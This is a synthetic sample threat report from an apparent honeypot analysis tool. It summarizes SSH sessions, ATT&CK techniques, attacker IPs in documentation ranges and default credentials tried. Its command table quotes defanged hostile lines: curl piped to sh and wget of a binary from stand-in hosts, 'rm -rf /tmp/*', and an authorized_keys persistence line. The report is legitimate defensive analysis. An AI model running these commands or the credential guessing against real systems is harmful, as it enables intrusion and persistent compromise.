# Sample Threat Report (synthetic data)

_Produced by `make report` from `sample_data/cowrie_sample.json`. Every IP, URL and hash here is synthetic (RFC 5737 documentation ranges); none of it is real attack data._

## Summary

Between **2026-01-01 00:51:00+00:00** and **2026-01-02 23:34:49+00:00** the honeypot recorded **60 sessions** from **17 unique IPs**.

| Metric | Value |
|---|---|
| Sessions | 60 |
| Unique source IPs | 17 |
| Failed logins | 60 |
| Successful logins | 48 (80% of sessions) |
| Sessions that ran commands | 48 (80%) |
| Payload URLs | 2 |
| Unique payload hashes | 1 |
| IPs blocked by the IPS | 0 |

Busiest interval: **2026-01-01T04:00:00+00:00** with 3 sessions.

## MITRE ATT&CK techniques

| Technique | Name | Sessions | Share |
|---|---|---|---|
| [T1078](https://attack.mitre.org/techniques/T1078/) | Valid Accounts | 48 | 80% |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004/) | Unix Shell | 48 | 80% |
| [T1110.001](https://attack.mitre.org/techniques/T1110/001/) | Brute Force: Password Guessing | 32 | 53% |
| [T1105](https://attack.mitre.org/techniques/T1105/) | Ingress Tool Transfer | 22 | 37% |
| [T1070.004](https://attack.mitre.org/techniques/T1070/004/) | Indicator Removal: File Deletion | 14 | 23% |
| [T1082](https://attack.mitre.org/techniques/T1082/) | System Information Discovery | 13 | 22% |
| [T1033](https://attack.mitre.org/techniques/T1033/) | System Owner/User Discovery | 13 | 22% |
| [T1098.004](https://attack.mitre.org/techniques/T1098/004/) | Account Manipulation: SSH Authorized Keys | 13 | 22% |
| [T1053.003](https://attack.mitre.org/techniques/T1053/003/) | Scheduled Task/Job: Cron | 13 | 22% |
| [T1222.002](https://attack.mitre.org/techniques/T1222/002/) | Linux File Permissions Modification | 8 | 13% |

## Top attacker IPs

| IP | Country | ASN | Sessions | Failed logins | Downloads |
|---|---|---|---|---|---|
| `198.51.100.12` | private | unknown | 5 | 6 | 0 |
| `198.51.100.15` | private | unknown | 5 | 2 | 0 |
| `198.51.100.13` | private | unknown | 5 | 8 | 1 |
| `203.0.113.9` | private | unknown | 5 | 4 | 0 |
| `198.51.100.10` | private | unknown | 4 | 3 | 1 |
| `198.51.100.18` | private | unknown | 4 | 3 | 0 |
| `203.0.113.5` | private | unknown | 4 | 0 | 0 |
| `198.51.100.20` | private | unknown | 4 | 5 | 1 |
| `198.51.100.14` | private | unknown | 4 | 4 | 1 |
| `198.51.100.21` | private | unknown | 4 | 6 | 2 |

## Sessions by country

| Country | Sessions |
|---|---|
| private | 60 |

## Top credentials tried

| Username:password | Attempts |
|---|---|
| `root:123456` | 22 |
| `guest:guest` | 14 |
| `ubnt:ubnt` | 14 |
| `root:vizxv` | 13 |
| `support:support` | 13 |
| `root:12345` | 12 |
| `root:root` | 10 |
| `admin:admin` | 10 |

## Top commands

| Command | Count |
|---|---|
| `curl -s hxxp://192[.]0[.]2[.]77/m.sh \| sh` | 14 |
| `rm -rf /tmp/*` | 14 |
| `uname -a` | 13 |
| `cat /proc/cpuinfo` | 13 |
| `whoami` | 13 |
| `echo 'ssh-rsa AAAA... key' >> ~/.ssh/authorized_keys` | 13 |
| `crontab -l` | 13 |
| `cd /tmp` | 8 |
| `wget hxxp://192[.]0[.]2[.]50/bins/x.arm7 -O /tmp/.x` | 8 |
| `chmod +x /tmp/.x` | 8 |

## Payload indicators

Treat these as live malware infrastructure. URLs in this report are defanged (`hxxp`, `[.]`).

| URL |
|---|
| `hxxp://192[.]0[.]2[.]50/bins/x.arm7` |
| `hxxp://192[.]0[.]2[.]77/m.sh` |

| SHA-256 |
|---|
| `9f2b1c6d0e7a4b3c8d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4` |
